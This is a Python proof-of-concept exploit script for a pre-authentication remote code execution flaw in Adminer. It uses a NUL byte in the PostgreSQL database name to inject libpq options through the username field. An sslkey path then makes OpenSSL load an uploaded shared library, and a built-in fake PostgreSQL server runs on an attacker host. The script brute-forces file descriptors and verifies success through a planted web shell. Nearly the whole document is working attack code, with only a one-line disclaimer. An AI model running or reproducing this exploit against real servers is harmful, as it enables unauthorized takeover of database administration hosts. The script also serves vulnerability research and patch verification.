#!/usr/bin/env python3
"""
Adminer GHSA-ppcf-545x-q33p — Pre-Auth RCE Proof of Concept
===========================================================

Exploits the NUL byte in the PDO PostgreSQL database name (db=a%00) to make
libpq interpret the Adminer username as connection options. An attacker
hostname and sslkey=/proc/self/fd/<fd>:k cause OpenSSL to load the uploaded
shared library as an engine, executing its constructor.

Usage:
    python3 poc.py https://target.example/adminer.php --server gitee.com:2222
    python3 poc.py https://target.example/adminer.php \
        --advertise ATTACKER_IP:5432 --listen 0.0.0.0:5432

For authorized security testing and education only.
"""
import argparse
import html
import os
import re
import socketserver
import sys
import threading
import time
from urllib.parse import urlencode, urlparse, urlunparse

import requests

try:
    import urllib3

    urllib3.disable_warnings()
except Exception:
    pass

UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/126.0 Safari/537.36"
)

# File descriptor candidates, ordered by how commonly they are observed.
FD_CANDIDATES = [6, 5, 11, 15, 7, 8, 9, 10, 12, 13, 14, 16, 4, 3]

SHELL_NAME = "adminer_poc.php"
MARKER = "ADMINER_POC_OK"


def opts_for(fd: int) -> str:
    """libpq options injected through the username field."""
    return (
        "sslmode=require "
        "sslcert=/etc/ssl/certs/ca-certificates.crt "
        f"sslkey=/proc/self/fd/{fd}:k "
        "application_name=z"
    )


def base_dir(url: str) -> str:
    p = urlparse(url)
    path = p.path.rsplit("/", 1)[0] + "/"
    return urlunparse((p.scheme, p.netloc, path, "", "", ""))


class FakePGHandler(socketserver.BaseRequestHandler):
    """Minimal TCP endpoint that accepts libpq's SSLRequest with 'S'."""

    def handle(self):
        sock = self.request
        try:
            sock.settimeout(2)
            try:
                sock.recv(8)  # PostgreSQL SSLRequest packet
            except Exception:
                pass
            sock.sendall(b"S")  # SSL supported

            # Keep the connection alive while libpq loads the OpenSSL engine.
            deadline = time.time() + 2
            while time.time() < deadline:
                try:
                    data = sock.recv(8192)
                    if not data:
                        break
                except Exception:
                    break
        finally:
            try:
                sock.close()
            except Exception:
                pass


class ThreadingTCPServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


def start_fake_pg(listen: str):
    host, port = listen.rsplit(":", 1)
    server = ThreadingTCPServer((host, int(port)), FakePGHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


def exploit(url: str, db_server: str, lib: bytes, timeout: int = 12) -> int:
    session = requests.Session()
    session.headers.update(
        {
            "User-Agent": UA,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
        }
    )

    try:
        resp = session.get(url, timeout=timeout, verify=False, allow_redirects=True)
    except Exception as exc:
        print(f"[-] GET failed: {exc}")
        return 1

    final = resp.url
    text = resp.text or ""
    if "adminer" not in text.lower():
        print(f"[-] Target does not look like Adminer (HTTP {resp.status_code})")
        return 1

    match = re.search(r"name=['\"]token['\"] value=['\"]([^'\"]+)", text)
    if not match:
        print("[-] Could not find Adminer login token")
        return 1
    token = match.group(1)

    print(f"[*] Target: {final}")
    print(f"[*] Fake DB server given to target: {db_server}")
    print(f"[*] Trying file descriptor candidates: {FD_CANDIDATES}")

    for fd in FD_CANDIDATES:
        user = opts_for(fd)

        login_data = [
            ("token", token),
            ("auth[driver]", "pgsql"),
            ("auth[server]", db_server),
            ("auth[username]", user),
            ("auth[password]", "x"),
            ("auth[db]", "a"),
        ]

        try:
            session.post(
                final,
                data=login_data,
                timeout=timeout,
                verify=False,
                allow_redirects=False,
                headers={"Referer": final, "Connection": "close"},
            )
        except Exception as exc:
            print(f"[-] fd {fd}: login POST failed: {exc}")
            continue

        params = [
            ("pgsql", db_server),
            ("username", user),
            ("db", "a\x00"),
            ("ext", "pdo"),
        ]
        query_url = final + ("&" if "?" in final else "?") + urlencode(params)

        started = time.time()
        try:
            r2 = session.post(
                query_url,
                data=lib,
                timeout=timeout,
                verify=False,
                allow_redirects=False,
                headers={
                    "Content-Type": "application/octet-stream",
                    "Referer": final,
                    "Connection": "close",
                },
            )
        except Exception as exc:
            print(f"[-] fd {fd}: trigger POST failed: {exc}")
            continue
        elapsed = time.time() - started
        body = html.unescape(r2.text or "")

        if "could not bind to the requested symbol name" in body:
            print(f"[+] Engine loaded with fd={fd} ({elapsed:.2f}s)")
            shell_url = base_dir(final) + SHELL_NAME + "?c=id"
            try:
                check = session.get(
                    shell_url + "&z=" + str(time.time()),
                    timeout=min(timeout, 10),
                    verify=False,
                )
            except Exception as exc:
                print(f"[!] Shell check failed: {exc}")
                return 1

            if MARKER in (check.text or ""):
                print(f"[+] RCE confirmed via {shell_url}\n")
                print((check.text or "").strip())
                return 0

            print(f"[!] Engine loaded but marker shell not found at {shell_url}")
            print(f"    HTTP {check.status_code}: {(check.text or '')[:200]!r}")
            return 1

        if "could not load SSL engine" in body:
            print(f"[-] fd {fd}: wrong file descriptor")
            continue

        if "SQLSTATE" in body:
            print("[!] PDO connected but could not reach the fake server.")
            print("    Check outbound connectivity or --server/--advertise.")
            return 1
        if "Invalid credentials" in body:
            print("[-] PDO PostgreSQL path unavailable (Invalid credentials).")
            return 1
        if "None of the supported PHP extensions" in body:
            print("[-] pdo_pgsql is not available on the target.")
            return 1
        if "Too many unsuccessful logins" in body:
            print("[-] Too many unsuccessful login attempts (Adminer login limit).")
            return 1
        if "Session expired" in body:
            print("[-] Adminer session expired.")
            return 1

        print(f"[-] fd {fd}: unexpected response HTTP {r2.status_code}")
        print(f"    {(body or '')[:200]!r}")
        return 1

    print("[-] No working file descriptor found.")
    return 1


def main() -> int:
    parser = argparse.ArgumentParser(
        description="Adminer GHSA-ppcf-545x-q33p pre-auth RCE PoC"
    )
    parser.add_argument("url", help="Adminer URL (e.g. https://host/adminer.php)")
    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument(
        "--server",
        help="host:port the target connects to (any TCP service sending 'S' first)",
    )
    group.add_argument(
        "--advertise",
        help="host:port to give the target; starts the built-in fake server",
    )
    parser.add_argument(
        "--listen",
        default="0.0.0.0:5432",
        help="listen address for the built-in fake server (default: 0.0.0.0:5432)",
    )
    parser.add_argument(
        "--payload",
        default=os.path.join(os.path.dirname(os.path.abspath(__file__)), "lib.so"),
        help="path to the payload shared library (default: ./lib.so)",
    )
    parser.add_argument("--timeout", type=int, default=12, help="HTTP timeout in seconds")
    args = parser.parse_args()

    if not os.path.isfile(args.payload):
        print(f"[-] Payload not found: {args.payload}")
        print("    Build it with: make")
        return 1

    with open(args.payload, "rb") as f:
        lib = f.read()

    # Ensure the body is over PHP's 16 KB temp-file threshold.
    if len(lib) < 17000:
        lib += b"\x00" * (17000 - len(lib))

    if args.advertise:
        print(f"[*] Starting built-in fake PostgreSQL server on {args.listen}")
        start_fake_pg(args.listen)
        db_server = args.advertise
    else:
        db_server = args.server

    return exploit(args.url, db_server, lib, timeout=args.timeout)


if __name__ == "__main__":
    sys.exit(main())
